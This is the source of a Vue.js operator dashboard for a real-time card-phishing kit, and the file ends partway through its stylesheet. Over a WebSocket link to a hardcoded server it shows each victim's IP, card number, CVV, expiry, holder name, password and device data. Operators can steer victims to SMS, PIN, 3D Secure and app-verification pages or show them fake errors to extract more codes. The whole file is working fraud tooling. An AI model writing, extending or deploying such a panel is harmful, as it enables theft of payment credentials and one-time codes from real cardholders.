<template>
  <div class="nx-monitor-v3 modern-compact-ui">
    <header class="monitor-header">
      <div class="header-left">
        <div class="brand">控制台 <span class="version">V3.0</span></div>
        <div class="stat-group">
          <div class="stat-item" :class="isWsConnected ? 'online' : 'offline'">
            <span class="dot"></span> {{ isWsConnected ? '实时连接中' : '连接已断开' }}
          </div>
          <div class="stat-item">
            <i class="el-icon-monitor"></i> 活跃终端: <span class="highlight">{{ onlineCount }}</span>
          </div>
        </div>
      </div>
      <div class="header-right">
        <el-button size="mini" type="danger" icon="el-icon-delete" @click="handleDeleteOfflineData">清理冗余</el-button>
        <el-divider direction="vertical"></el-divider>
        <i class="el-icon-refresh action-icon" @click="handleRefresh"></i>
        <i class="el-icon-full-screen action-icon" @click="toggleFullScreen"></i>
      </div>
    </header>

    <main class="monitor-body">
      <transition-group name="staggered-list" tag="div" class="user-grid">
        <div v-for="user in userList" :key="user.sessionId"
             class="compact-card list-complete-item"
             v-if="!isCardNeedHide(user)">
          <div class="col-meta">
            <div class="meta-id">
              <span class="label">编号:</span>
              <span class="val">{{ user.id }}</span>
            </div>
            <div class="meta-time">{{ user.relativeTime }}前</div>
          </div>

          <div class="col-content">
            <div class="row-top">
              <el-popover
                placement="top-start"
                width="780"
                trigger="click"
                popper-class="card-detail-popover"
                :key="user.sessionId"
              >
                <div class="popover-card-content">
                  <div class="verify-tip" v-if="!isCardVerified">
                    此号码暂未通过校验规则
                  </div>

                  <div class="card-style-tabs">
                    编号: {{ user.id }}
                    <el-button
                      type="primary"
                      size="mini"
                      @click="currentCardStyle = 'normal'"
                      :class="{active: currentCardStyle === 'normal'}"
                    >
                      卡样式(常规)
                    </el-button>
                    <el-button
                      size="mini"
                      plain
                      @click="currentCardStyle = 'simple'"
                      :class="{active: currentCardStyle === 'simple'}"
                    >
                      卡样式(精简)
                    </el-button>
                  </div>

                  <div class="card-info-row">
                    <div class="card-visual-section">
                      <div class="card-img-container">
                        <div v-if="currentCardStyle === 'normal'" class="bank-card-normal">
                          <div class="card-chip"></div>
                          <div class="card-brand">VISA</div>
                          <div class="card-number-display">
                            {{ formatCardNumber(user.cardInfo.card_number) }}
                          </div>
                          <div class="card-footer-info">
                            <div class="info-block">
                              <span class="label">Card Holder</span>
                              <span class="value">{{ user.cardInfo.card_holder }}</span>
                            </div>
                            <div class="info-block">
                              <span class="label">CVV</span>
                              <span class="value">{{ user.cardInfo.cvv }}</span>
                            </div>
                            <div class="info-block">
                              <span class="label">Expires</span>
                              <span class="value">{{ user.cardInfo.expiry_date }}</span>
                            </div>
                          </div>
                        </div>

                        <div v-else class="bank-card-simple">
                          <div class="simple-content">
                            <div class="simple-brand">{{ user.cardInfo.brand }}</div>
                            <div class="simple-number">{{ formatCardNumber(user.cardInfo.card_number) }}</div>
                            <div class="simple-expiry">Exp: {{ user.cardInfo.expiry_date }}</div>
                          </div>
                        </div>
                      </div>
                    </div>

                    <div class="bin-info-section" v-if="backendForm.showBinInfo">
                      <div class="bin-info-item" v-for="(item, idx) in binInfoList" :key="idx">
                        <span class="bin-label">{{ item.label }}</span>
                        <span class="bin-value">{{ getBinValue(item.key, user.cardInfo) }}</span>
                      </div>
                      <div class="bin-action">
                        <a href="javascript:;" class="bin-link" @click="goToBinChecker(user.cardInfo.bin)">
                          跳转查看BIN详情
                        </a>
                      </div>
                    </div>
                  </div>

                  <div class="device-info-row">
                    <div class="info-item">
                      <span class="info-label">浏览器UA</span>
                      <span class="info-value">{{ user.cardInfo.userAgent }}</span>
                    </div>
                    <div class="info-item">
                      <span class="info-label">设备详情</span>
                      <span class="info-value">{{ user.cardInfo.deviceInfo }}</span>
                    </div>
                  </div>
                </div>

                <div
                  slot="reference"
                  class="card-type-tag"
                  :class="getCardTypeClass(user)"
                >
                  <i class="el-icon-bank-card"></i>
                  <span class="type-text">{{ getCardTypeText(user) }}</span>
                </div>
              </el-popover>

              <div v-if="getCardHeadRemark(user)" class="pill remark-pill" @click="copyToClipboard(getCardHeadRemark(user), '卡备注')">
                <i class="el-icon-info"></i> {{ getCardHeadRemark(user) }}
              </div>
              <div class="pill business-pill clickable-copy" @click="copyToClipboard(getCardLevel(user), '卡级')" v-if="getCardLevel(user)">
                {{ getCardLevel(user) }}
              </div>
              <div class="pill business-pill clickable-copy" @click="copyToClipboard(getCardIssuer(user), '银行名')" v-if="getCardIssuer(user)">
                {{ getCardIssuer(user) }}
              </div>
              <div class="pill ip-pill">
                <i class="el-icon-location-information"></i> {{ user.userIp }}
              </div>

              <template v-for="(val, key) in getLatestBusinessData(user)">
                <div
                  class="pill business-pill clickable-copy"
                  :class="{ 'highlight-card-pill': (key === 'card_number' || key === 'card') && getCardHighlightStatus(user) }"
                  @click="copyToClipboard(val, translateKey(key))"
                >
                  <span class="p-key">{{ translateKey(key) }}:</span>
                  <span class="p-val">{{ val }}</span>
                  <i v-if="(key === 'card_number' || key === 'card') && getCardHighlightStatus(user)"
                     class="el-icon-star-on highlight-icon"
                     title="重点卡头"></i>
                </div>
              </template>

              <div v-if="Object.keys(getLatestBusinessData(user)).length === 0" class="pill empty-pill">
                等待交互数据...
              </div>
            </div>

            <div class="row-bottom">
              <span class="current-status-tag">
                <i class="el-icon-loading" v-if="user.currentStatus && user.currentStatus.includes('填写')"></i>
                状态: {{ user.currentStatus || '待机' }}
              </span>

              <span class="path-chain">
                <template v-for="(node, idx) in user.pageLink">
                  <el-popover
                    placement="top"
                    width="300"
                    trigger="click"
                    popper-class="history-popover"
                    :key="`popover-${idx}`"
                  >
                    <div class="popover-content">
                      <div class="popover-title">{{ node.page }} - 数据详情</div>
                      <div v-for="(snap, sIdx) in node.dataList" :key="sIdx" class="pop-snap-item">
                        <div class="snap-time">记录时间: {{ formatTime(snap._updateTime) }}</div>
                        <div v-for="(v, k) in filterBusinessData(snap)" :key="k" class="snap-row" @click="copyToClipboard(v, k)">
                          <span class="k">{{ translateKey(k) }}:</span>
                          <span class="v">{{ v }}</span>
                        </div>
                      </div>
                    </div>
                    <span slot="reference" class="path-node" :class="{'is-last': idx === user.pageLink.length - 1}">
                      {{ node.page }}({{node.dataList.length}}条数据)
                    </span>
                  </el-popover>
                  <i v-if="idx < user.pageLink.length - 1" class="el-icon-arrow-right" :key="'arrow'+idx"></i>
                </template>
              </span>
            </div>
          </div>

          <div class="col-ops">
            <div class="operation-group">
              <el-dropdown trigger="click" @command="(cmd) => handleCommand(cmd, user)" class="margin-right-10">
                <el-button-group>
                  <el-button size="mini" type="primary" icon="el-icon-position">跳转控制</el-button>
                  <el-button size="mini" type="primary" class="dropdown-arrow-btn">
                    <i class="el-icon-arrow-down"></i>
                  </el-button>
                </el-button-group>
                <el-dropdown-menu slot="dropdown" class="monitor-dropdown">
                  <el-dropdown-item v-for="opt in jumpOptions" :key="opt.label" :command="opt.command" :divided="opt.divided" :class="opt.customClass">
                    <i :class="opt.icon"></i> {{ opt.label }}
                  </el-dropdown-item>
                </el-dropdown-menu>
              </el-dropdown>

              <el-dropdown trigger="click" @command="(cmd) => handleCommand(cmd, user)">
                <el-button-group>
                  <el-button size="mini" type="warning" plain icon="el-icon-warning-outline">拒绝/错误</el-button>
                  <el-button size="mini" type="warning" plain class="dropdown-arrow-btn">
                    <i class="el-icon-arrow-down"></i>
                  </el-button>
                </el-button-group>
                <el-dropdown-menu slot="dropdown" class="monitor-dropdown danger-menu">
                  <el-dropdown-item v-for="opt in rejectOptions" :key="opt.label" :command="opt.command" :divided="opt.divided" :class="opt.customClass">
                    <i :class="opt.icon"></i> {{ opt.label }}
                  </el-dropdown-item>
                </el-dropdown-menu>
              </el-dropdown>
            </div>

            <div class="icon-actions">
              <i class="el-icon-time icon-btn" @click="toggleDetails(user)" title="展开/收起完整历史"></i>
              <i class="el-icon-delete icon-btn disconnect" @click="confirmDisconnect(user)" title="断开连接"></i>
            </div>
          </div>

          <el-collapse-transition>
            <div v-if="user.showDetails" class="expanded-history-panel">
              <el-timeline size="small">
                <el-timeline-item v-for="(node, nIdx) in user.pageLink" :key="nIdx" :timestamp="formatTime(node.entryTime)">
                  <div class="node-detail">
                    <span class="node-page">{{ node.page }}</span>
                    <div class="snapshot-mini-list">
                      <div v-for="(snapshot, sIdx) in node.dataList" :key="sIdx" class="mini-snapshot" v-if="hasRealData(snapshot)">
                        <span class="snap-time">[{{ formatTime(snapshot._updateTime) }}]</span>
                        <span v-for="(v, k) in filterBusinessData(snapshot)" :key="k" class="snap-kv" @click="copyToClipboard(v, k)">
                          {{ translateKey(k) }}: {{ v }}
                        </span>
                      </div>
                    </div>
                  </div>
                </el-timeline-item>
              </el-timeline>
            </div>
          </el-collapse-transition>
        </div>
      </transition-group>
      <el-empty v-if="userList.length === 0" description="等待终端接入..." :image-size="120"></el-empty>
    </main>

    <el-dialog title="远程URL指派" :visible.sync="redirectDialogVisible" width="380px">
      <el-form label-position="top">
        <el-form-item label="请输入目标页面路径">
          <el-input v-model="redirectUrl" placeholder="/login_auth.html" clearable>
            <template slot="prepend">URL</template>
          </el-input>
        </el-form-item>
      </el-form>
      <div slot="footer">
        <el-button size="small" @click="redirectDialogVisible = false">取消</el-button>
        <el-button size="small" type="primary" @click="executeRedirect">确认跳转</el-button>
      </div>
    </el-dialog>
  </div>
</template>

<script>
import SockJS from 'sockjs-client';
import Stomp from 'stompjs';
import {getSystemConfig} from "@/api/system/userConfig";

export default {
  name: 'TrackerMonitorV3',
  data() {
    return {
      rejectHeads: [],
      cardHighlightList: [],
      backendForm: { showSourceNameDomain: true, showBinInfo: true, showClientNamePassword: true },
      userList: [],
      currentCardStyle: 'normal',
      isCardVerified: false,
      isWsConnected: false,
      stompClient: null,
      onlineCount: 0,
      redirectDialogVisible: false,
      redirectUrl: '',
      activeUser: null,
      timer: null,
      binInfoList: [
        { label: 'BIN/IIN', key: 'bin' },
        { label: '卡牌', key: 'brand' },
        { label: '种类', key: 'type' },
        { label: '级别', key: 'level' },
        { label: '发行行', key: 'issuer' }
      ],
      jumpOptions: [
        { label: '登录页', command: 'to_login', icon: 'el-icon-user' },
        { label: '信息页', command: 'to_billing', icon: 'el-icon-bank-card' },
        { label: '填卡页', command: 'to_card', icon: 'el-icon-edit-outline' },
        { label: '验证码验证', command: 'to_sms', icon: 'el-icon-message' },
        { label: '登录验证码验证', command: 'to_login_sms', icon: 'el-icon-mobile-phone' },
        { label: 'APP验证', command: 'to_app', icon: 'el-icon-set-up' },
        { label: 'PING验证', command: 'to_pin', icon: 'el-icon-cpu' },
        { label: '运通CVV验证', command: 'to_amex', icon: 'el-icon-key' },
        { label: '拨号验证', command: 'to_call', icon: 'el-icon-phone-outline' },
        { label: '3D Secure验证', command: 'to_3d', icon: 'el-icon-lock' },
        { label: '解除使用限制页', command: 'to_unlock', icon: 'el-icon-unlock' },
        { label: '跳转完成', command: 'to_success', icon: 'el-icon-circle-check', customClass: 'text-success' },
        { label: '手动输入URL', command: 'Redirect', icon: 'el-icon-link', divided: true }
      ],
      rejectOptions: [
        { label: '账号密码错误', command: 'err_login', icon: 'el-icon-circle-close' },
        { label: '拒绝卡号', command: 'err_card', icon: 'el-icon-warning' },
        { label: '验证码错误', command: 'err_sms', icon: 'el-icon-chat-dot-square' },
        { label: '登录验证码错误', command: 'err_login_sms', icon: 'el-icon-error', divided: true },
        { label: 'APP认证失败', command: 'err_app', icon: 'el-icon-remove-outline' },
        { label: 'PIN码错误', command: 'err_pin', icon: 'el-icon-monitor' },
        { label: '运通AMEX码错误', command: 'err_amex', icon: 'el-icon-key' },
        { label: '拨号认证错误', command: 'err_call', icon: 'el-icon-phone' },
        { label: '3D Secure验证错误', command: 'err_3d', icon: 'el-icon-circle-close' },
        { label: '解除使用限制错误', command: 'err_unlock', icon: 'el-icon-warning-outline' },
        { label: '强制切断连接', command: 'disconnect', icon: 'el-icon-switch-button', customClass: 'text-danger', divided: true }
      ],
      cardHeadRemarkMap: {},
      cardHeadRemarkList: []
    };
  },
  created() {
    this.initWebSocket();
    this.startTimeTick();
    this.getSysUserConfig();
  },
  beforeDestroy() {
    this.timer && clearInterval(this.timer);
    this.stompClient && this.stompClient.disconnect();
  },
  methods: {
    startTimeTick() {
      this.timer = setInterval(() => {
        const now = new Date().getTime();
        this.userList.forEach(user => {
          if (!user.updateTime) return;
          const diff = Math.floor((now - new Date(user.updateTime).getTime()) / 1000);
          let display = '';
          if (diff < 60) display = `${diff}秒`;
          else if (diff < 3600) display = `${Math.floor(diff / 60)}分钟`;
          else if (diff < 86400) display = `${Math.floor(diff / 3600)}小时`;
          else display = `${Math.floor(diff / 86400)}天`;
          this.$set(user, 'relativeTime', display);
        });
      }, 1000);
    },
    copyToClipboard(text, label) {
      if (!text) return this.$message.warning(`暂无${label}可复制`);
      try {
        navigator.clipboard.writeText(text).then(() => {
          this.$message({ message: `${label} 已成功复制到剪贴板`, type: 'success', duration: 1500 });
        });
      } catch (e) {
        // 兼容低版本浏览器
        const input = document.createElement('textarea');
        input.value = text;
        document.body.appendChild(input);
        input.select();
        document.execCommand('copy');
        document.body.removeChild(input);
        this.$message({ message: `${label} 已成功复制到剪贴板`, type: 'success', duration: 1500 });
      }
    },
    getCardHighlightStatus(user) {
      // 1. 安全校验：如果配置列表为空或用户信息不存在，不进行高亮
      if (!this.cardHighlightList || this.cardHighlightList.length === 0) return false;
      if (!user || !user.businessPreview || !user.businessPreview.card_number) return false;

      // 2. 获取纯数字卡号
      const pureCardNum = user.businessPreview.card_number.replace(/\s/g, "");

      // 3. 校验卡号是否以高亮列表中的任何一个开头
      return this.cardHighlightList.some(highlightHead => {
        const head = highlightHead.toString().trim();
        return head && pureCardNum.startsWith(head);
      });
    },
    getCardHeadRemark(user) {
      // 1. 非空校验：用户、卡片信息、卡号不存在时，返回空
      if (!user || !user.businessPreview || !user.businessPreview.card_number) {
        return "";
      }
      // 2. 获取纯卡号（去除空格，与配置中的卡头格式统一）
      const pureCardNum = user.businessPreview.card_number.replace(/\s/g, "");
      if (!pureCardNum) {
        return "";
      }
      // 3. 遍历卡头备注映射，匹配卡号前缀（卡头即为卡号前缀，如6位卡头匹配卡号前6位）
      for (const [cardHead, remark] of Object.entries(this.cardHeadRemarkMap)) {
        if (!cardHead) continue;
        // 匹配规则：卡号以该卡头开头（如卡号前6位等于配置中的卡头）
        if (pureCardNum.startsWith(cardHead)) {
          return remark; // 返回匹配到的备注
        }
      }
      // 4. 无匹配时返回空字符串
      return "";
    },

    splitSafe(str, separator = '|') {
      // 安全分割字符串，返回清洗后的数组
      if (typeof str !== 'string' || str.trim() === '') {
        return [];
      }
      return str.split(separator)
        .map(item => item.trim())
        .filter(item => item !== '');
    },

    // 调用方式（简化getSysUserConfig中的逻辑）
    async getSysUserConfig() {
      const res = await getSystemConfig();
      const result = res.result;
      if (result.cardHeadConfig) {
        if (result.cardHeadConfig.highlightHeads1) {
          this.cardHighlightList = this.splitSafe(result.cardHeadConfig.highlightHeads1 + "", "|");
        }
        if (result.cardHeadConfig.hideInControl) {
          this.rejectHeads = this.splitSafe(result.cardHeadConfig.rejectHeads + "");
        }
        this.userList = [...this.userList];
      }

      // 新增：解析remark1，构建卡头备注映射
      if (result.cardHeadConfig && result.cardHeadConfig.remark1) {
        // 第一步：按换行符\n分割，得到每一行的字符串数组
        this.cardHeadRemarkList = this.splitSafe(result.cardHeadConfig.remark1 + "", "\n");
        // 第二步：初始化映射对象
        this.cardHeadRemarkMap = {};
        // 第三步：循环每一行，按|分割，提取卡头和备注
        this.cardHeadRemarkList.forEach(line => {
          if (!line) return;
          // 按|分割每一行数据（格式：卡头|地区|备注）
          const lineArr = this.splitSafe(line, "|");
          // 确保分割后至少有3个元素（卡头、地区、备注），避免数据异常
          if (lineArr.length >= 3) {
            const cardHead = lineArr[0].trim(); // 第1个元素：卡头（如123456、234567）
            const region = lineArr[1].trim();   // 第2个元素：地区（如US、China）
            const remark = lineArr[2].trim();  // 第3个元素：备注（如remark、remark01）
            // 存储到映射中：key=卡头，value=完整备注（可自定义格式，如“地区-备注”）
            this.cardHeadRemarkMap[cardHead] = `${region} - ${remark}`;
            // 若只需纯备注，可改为：this.cardHeadRemarkMap[cardHead] = remark;
          }
        });
      }

      if (result.backendConfig) {
        this.backendForm.showBinInfo = result.backendConfig.showBinInfo
        this.backendForm.showClientNamePassword = result.backendConfig.showClientNamePassword
        this.backendForm.showSourceNameDomain = result.backendConfig.showSourceNameDomain
      }
      if (result.backendConfig) this.backendForm = { ...this.backendForm, ...result.backendConfig };
    },
    initWebSocket() {
      const adminId = 'ADM-' + Math.random().toString(36).substr(2, 4).toUpperCase();
      const socket = new SockJS('http://47.237.122.82:81/ws/tracker?session-id=' + adminId);
      this.stompClient = Stomp.over(socket);
      this.stompClient.debug = null;
      this.stompClient.connect({ 'session-id': adminId }, () => {
        this.isWsConnected = true;
        // 替换原来的订阅代码
        this.stompClient.subscribe('/topic/updates', (msg) => {
          try {
            // 步骤1：校验msg.body是否存在且为非空字符串
            if (!msg || !msg.body || typeof msg.body !== 'string' || msg.body.trim() === '') {
              console.warn('收到无效的WebSocket消息体：', msg);
              return;
            }
            // 步骤2：安全解析JSON，捕获解析异常
            let messageData;
            try {
              messageData = JSON.parse(msg.body.trim());
            } catch (parseErr) {
              console.error('JSON解析失败，消息体：', msg.body, '错误信息：', parseErr);
              return;
            }
            // 步骤3：校验解析后的数据是否有效
            if (!messageData || typeof messageData !== 'object') {
              console.warn('解析后的WebSocket数据无效：', messageData);
              return;
            }
            // 步骤4：正常更新用户列表
            this.updateUserList(messageData);
          } catch (err) {
            console.error('处理WebSocket消息失败：', err);
          }
        });
        this.stompClient.subscribe('/topic/online_stats', (msg) => {
          this.onlineCount = JSON.parse(msg.body).frontOnline || 0;
        });
        this.stompClient.send("/app/request_history", {}, "{}");
        this.stompClient.send("/app/request_online_stats", {}, "{}");
      }, () => {
        this.isWsConnected = false;
        setTimeout(() => this.initWebSocket(), 5000);
      });
    },
    updateUserList(data) {
      // 先校验入参是否有效
      if (!data || typeof data !== 'object') {
        console.warn('updateUserList入参无效：', data);
        return;
      }
      const sid = data.sessionId || data.session_id;
      if (data.event === 'Offline') {
        this.userList = this.userList.filter(u => u.sessionId !== sid);
        return;
      }

      const index = this.userList.findIndex(u => u.sessionId === sid);
      const showDetails = index > -1 ? this.userList[index].showDetails : false;
      const cardData = data.businessPreview || {};
      const updatedUser = {
        ...JSON.parse(JSON.stringify(data)),
        sessionId: sid,
        showDetails,
        cardInfo: {
          card_number: cardData.card_number,
          type: data.card_type,
          level: data.card_level,
          brand: data.card_brand,
          bin: cardData.bin,
          issuer: (() => {
            try {
              if (data.card_issuer && typeof data.card_issuer === 'string') {
                return JSON.parse(data.card_issuer)?.name || '';
              }
              return '';
            } catch (err) {
              console.warn('解析card_issuer失败：', data.card_issuer, err);
              return '';
            }
          })(),
          card_holder: cardData.card_holder,
          cvv: cardData.cvv,
          expiry_date: cardData.expiry_date,
          deviceInfo: data.deviceInfo,
          userAgent: data.userAgent,
        }
      };
      if (this.isCardNeedHide(updatedUser)) {
        if (index > -1) this.userList.splice(index, 1);
        return;
      }
      if (index > -1) {
        this.userList.splice(index, 1, updatedUser);
      } else {
        this.userList.unshift(updatedUser);
      }
    },
    // 判断卡号是否需要隐藏（匹配rejectHeads）
    isCardNeedHide(user) {
      // 1. 校验必要参数：拒绝卡头列表为空、用户/卡号不存在，直接返回false（不隐藏）
      if (!this.rejectHeads || this.rejectHeads.length === 0) return false;
      if (!user || !user.businessPreview) return false;

      // 2. 获取卡号并格式化（去除空格，避免格式干扰）
      const cardNumber = user.businessPreview.card_number || '';
      const pureCardNum = cardNumber.replace(/\s/g, ''); // 去除所有空格
      // if (!pureCardNum || pureCardNum.length < 6) return false; // 卡号长度不足6位，不匹配

      // 3. 提取卡号前6位（BIN号，与rejectHeads匹配）
      const cardBin = pureCardNum.substring(0, 6);

      // 前缀匹配（可选，若rejectHeads是短前缀，如4位，可使用）
      const isMatchPrefix = this.rejectHeads.some(rejectPrefix => {
        const purePrefix = rejectPrefix.trim();
        return pureCardNum.startsWith(purePrefix);
      });

      // 返回是否匹配（使用完整匹配，如需前缀匹配，替换为 isMatchPrefix）
      return isMatchPrefix;
    },
    getLatestBusinessData(user) {
      const result = {};
      if (user.businessPreview) {
        const business = user.businessPreview;
        Object.keys(business).forEach(key => {
          // 新增：若关闭“显示明文隐私数据”，password 等隐私字段 展示 *
          if (!this.backendForm.showClientNamePassword && key === 'password') {
             result[key] = "*********";
          }
          if (key!=='binData' && key!=='isHighlightCard' && key!=='highlightTip'
            && (!key.startsWith('card_') || key ==='card_holder' || key ==='card_number')
            && !result[key] && business[key]) {
            result[key] = business[key];
          }
        });
        return result
      }
      if (!user.pageLink) return result;

      [...user.pageLink].reverse().forEach(node => {
        if (node.dataList) {
          [...node.dataList].reverse().forEach(snap => {
            Object.keys(snap).forEach(key => {
              if (!key.startsWith('_') && !result[key] && snap[key]) {
                result[key] = snap[key];
              }
            });
          });
        }
      });
      return result;
    },
    translateKey(key) {
      const maps = {
        'card_holder': '用户名',
        'password': '密码',
        'card_number': '卡号',
        'cvv': 'CVV',
        'expiry_date': '有效期',
        'phone': '手机'
      };
      return maps[key] || key;
    },

    // 展开/收起历史详情
    toggleDetails(user) {
      this.$set(user, 'showDetails', !user.showDetails);
    },

    // 处理下拉框指令
    handleCommand(cmd, user) {
      if (cmd === 'Redirect') {
        this.$prompt('请输入跳转目标 URL', '手动跳转', {
          confirmButtonText: '执行跳转',
          cancelButtonText: '取消'
        }).then(({ value }) => {
          this.sendRemoteCommand(user.sessionId, 'Redirect', value);
        }).catch(() => {});
      } else if (cmd === 'disconnect') {
        this.$confirm('确定切断该会话连接吗?', '警告', { type: 'error' }).then(() => {
          this.stompClient.send("/app/disconnect", {}, user.sessionId);
        }).catch(() => {});
      } else {
        this.sendRemoteCommand(user.sessionId, 'Redirect', cmd);
      }
    },
    sendRemoteCommand(sessionId, command, value = null) {
      if (!this.stompClient) return;
      this.stompClient.send("/app/send_command", {}, JSON.stringify({
        session_id: sessionId,
        event: command,
        target_url: value
      }));
      this.$message.success(`指令 [${command}] 已下发`);
    },

    // 执行URL跳转
    executeRedirect() {
      if (!this.activeUser) return this.$message.warning('请选择目标终端');
      this.stompClient.send("/app/send_command", {}, JSON.stringify({
        event: 'Redirect',
        session_id: this.activeUser.sessionId,
        target_url: this.redirectUrl
      }));
      this.redirectDialogVisible = false;
      this.$message.success('指令已送达终端');
    },

    // 过滤业务数据
    filterBusinessData(snapshot) {
      const filtered = {};
      Object.keys(snapshot).forEach(key => {
        if (!key.startsWith('_')) {
          filtered[key] = snapshot[key];
        }
      });
      return filtered;
    },

    // 判断是否有真实数据
    hasRealData(snapshot) {
      return Object.keys(snapshot).some(key => !key.startsWith('_'));
    },

    // 格式化时间
    formatTime(timeStr) {
      if (!timeStr) return '--:--';
      const date = new Date(timeStr);
      return date.toTimeString().split(' ')[0];
    },

    // 跳转BIN校验页面
    goToBinChecker(bin) {
      if (!bin) {
        return this.$message.warning("暂无 BIN 号信息");
      }
      const url = `https://bincheck.io/details/${bin}`;
      window.open(url, '_blank');
    },

    // 清理离线数据
    handleDeleteOfflineData() {
      this.stompClient.send("/app/delete_offline", {}, "{}");
      this.$message.warning('正在清理全服缓存...');
    },

    // 刷新页面
    handleRefresh() {
      location.reload();
    },

    // 全屏切换
    toggleFullScreen() {
      if (!document.fullscreenElement) {
        document.documentElement.requestFullscreen().catch(err => {});
      } else {
        document.exitFullscreen().catch(err => {});
      }
    },

    // 确认断开连接
    confirmDisconnect(user) {
      this.$confirm('确定强制切断此连接？用户端将停止所有追踪。', '安全警告', { type: 'error' }).then(() => {
        this.stompClient.send("/app/disconnect", {}, user.sessionId);
      }).catch(() => {});
    },

    // 获取卡片类型样式类
    getCardTypeClass(user) {
      const cardType = user.cardInfo?.type;
      if (!user.cardInfo?.card_number) return 'empty-card';
      switch (cardType) {
        case 'CREDIT': return 'credit-card';
        case 'DEBIT': return 'debit-card';
        case 'PREPAID': return 'prepaid-card';
        default: return 'other-card';
      }
    },

    // 获取卡片类型文本
    getCardTypeText(user) {
      if (!user.cardInfo?.card_number) return '无卡信息';
      const typeMap = {
        'CREDIT': '信用卡',
        'DEBIT': '借记卡',
        'PREPAID': '预付卡'
      };
      return typeMap[user.cardInfo?.type] || user.cardInfo?.brand || '未知卡片';
    },

    // 格式化卡号
    formatCardNumber(num) {
      if (!num) return '';
      return num.replace(/\s/g, '').replace(/(\d{4})(?=\d)/g, '$1 ');
    },

    // 获取卡片级别
    getCardLevel(user) {
      return user.cardInfo?.level || '';
    },

    // 获取发卡行
    getCardIssuer(user) {
      return user.cardInfo?.issuer || '';
    },

    // 获取BIN信息对应值
    getBinValue(key, cardInfo) {
      if (!cardInfo) return '';
      return cardInfo[key] || '未知';
    }
  }
};
</script>

<style lang="scss" scoped>
/* 定义深色模式适配变量 */
.nx-monitor-v3 {
  /* 文本颜色 */
  --text-primary: var(--text-title, #333);
  --text-secondary: var(--text-main, #666);
  --text-muted: #999;

  /* 背景与边框 */
  --header-bg: transparent;
  --card-bg: rgba(255, 255, 255, 0.05); /* 核心优化：透明背景适配深色 */
  --card-border: var(--card-border, #e8e8e8);
  --item-bg-hover: rgba(var(--current-theme-rgb), 0.08);

  background: transparent;
  min-height: 100vh;
  display: flex;
  flex-direction: column;

  .monitor-header {
    background: var(--header-bg);
    height: 50px;
    display: flex;
    justify-content: space-between;
    align-items: center;
    padding: 0 20px;
    box-shadow: 0 1px 10px rgba(0, 0, 0, 0.1);
    position: sticky;
    top: 0;
    z-index: 100;

    .brand { font-weight: bold; color: var(--text-primary); }
    .stat-group {
      display: flex; gap: 15px; font-size: 12px; color: var(--text-secondary);
      .online .dot { background: #52c41a; box-shadow: 0 0 8px #52c41a; }
      .dot { width: 8px; height: 8px; border-radius: 50%; display: inline-block; margin-right: 5px; }
      .highlight { color: var(--current-theme); font-weight: bold; }
    }
    .action-icon { margin-left: 15px; cursor: pointer; color: var(--text-muted); &:hover { color: var(--current-theme); } }
  }

  .monitor-body {
    padding: 15px; flex: 1;
    .user-grid { display: flex; flex-direction: column; gap: 10px; }
  }

  .compact-card {
    background: var(--card-bg);
    border: 1px solid var(--card-border);
    backdrop-filter: blur(4px); /* 磨砂玻璃感 */
    border-radius: 8px;
    display: flex; flex-wrap: wrap; padding: 12px 20px; align-items: center;
    transition: all 0.3s cubic-bezier(0.25, 0.8, 0.25, 1);

    &:hover {
      border-color: var(--current-theme);
      box-shadow: 0 4px 15px rgba(0,0,0,0.2);
      transform: translateY(-1px);
    }

    .col-meta {
      width: 130px; border-right: 1px solid var(--card-border);
      .label { color: var(--text-muted); font-size: 12px; }
      .val { color: var(--text-primary); font-weight: bold; margin-left: 4px; }
      .meta-time { color: var(--current-theme); font-size: 11px; margin-top: 4px; font-weight: 600; }
    }

    .col-content {
      flex: 1; padding: 0 25px; display: flex; flex-direction: column; gap: 8px;
      .row-top { display: flex; flex-wrap: wrap; gap: 8px; }
      .row-bottom {
        display: flex; align-items: center; gap: 12px; font-size: 12px;
        .current-status-tag { color: #fa8c16; background: rgba(250, 140, 22, 0.1); padding: 2px 8px; border-radius: 4px; }
        .path-chain { color: var(--text-muted); .path-node { cursor: pointer; color: var(--text-secondary); &:hover { color: var(--current-theme); } &.is-last { color: var(--text-primary); font-weight: bold; } } }
      }
    }

    .pill {
      padding: 2px 10px; font-size: 12px; border-radius: 4px;
      background: rgba(255,255,255,0.05); color: var(--text-secondary); border: 1px solid var(--card-border);
      &.ip-pill { color: var(--current-theme); border-color: var(--current-theme); background: rgba(var(--current-theme-rgb), 0.05); }
      &.business-pill { cursor: pointer; &:hover { border-color: var(--current-theme); color: var(--current-theme); } .p-key { color: var(--text-muted); } .p-val { font-weight: bold; color: var(--text-primary); } }
      &.highlight-card-pill { border: 1.5px solid #f59e0b !important; background: rgba(245, 158, 11, 0.1) !important; color: #f59e0b !important; .p-val { color: #f59e0b !important; } }
    }

    .card-type-tag {
      padding: 2px 10px; border-radius: 4px; font-size: 12px; cursor: pointer; color: #fff;
      &.credit-card { background: #1e293b; border: 1px solid #334155; }
      &.debit-card { background: #064e3b; border: 1px solid #065f46; }
      &.empty-card { background: #334155; color: #94a3b8; }
    }

    .col-ops {
      display: flex; align-items: center; gap: 12px;
      .icon-btn { font-size: 18px; color: var(--text-muted); cursor: pointer; &:hover { color: var(--current-theme); } &.disconnect:hover { color: #ff4d4f; } }
    }
  }

  .expanded-history-panel {
    width: 100%; margin-top: 15px; padding: 15px; border-radius: 8px;
    background: rgba(0,0,0,0.1); border: 1px solid var(--card-border);
    .node-page { color: var(--current-theme); font-weight: bold; }
    .snap-kv { background: rgba(255,255,255,0.05); padding: 2px 8px; border-radius: 4px; margin-right: 6px; cursor: pointer; &:hover { background: var(--current-theme); color: #fff; } }
  }
}

/* Popover 特殊适配（浮层由于脱离文档流，需单独处理背景） */
.card-detail-popover {
  padding: 0 !important;
  border-radius: 8px;
  box-shadow: 0 4px 20px rgba(0, 0, 0, 0.15) !important;
  border: 1px solid #ebeef5;

  .popover-card-content {
    width: 100%;
    overflow: hidden;
  }

  // 校验提示（匹配截图）
  .verify-tip {
    color: #e6a23c;
    font-size: 14px;
    padding: 10px 20px;
    background: #fff7e6;
    border-bottom: 1px solid #f5f5f5;
  }

  // 卡样式切换标签（匹配截图）
  .card-style-tabs {
    margin: 15px 20px;
    font-size: 14px;
    line-height: 32px;
    display: flex;
    align-items: center;

    .el-button {
      margin-left: 10px;
      padding: 2px 10px;
      height: 32px;
      &.active {
        background: #1890ff;
        color: #fff;
        border-color: #1890ff;
      }
      &.plain {
        background: #fff;
        color: #666;
        border-color: #dcdfe6;
      }
    }
  }

  // 卡片+右侧信息布局（匹配截图）
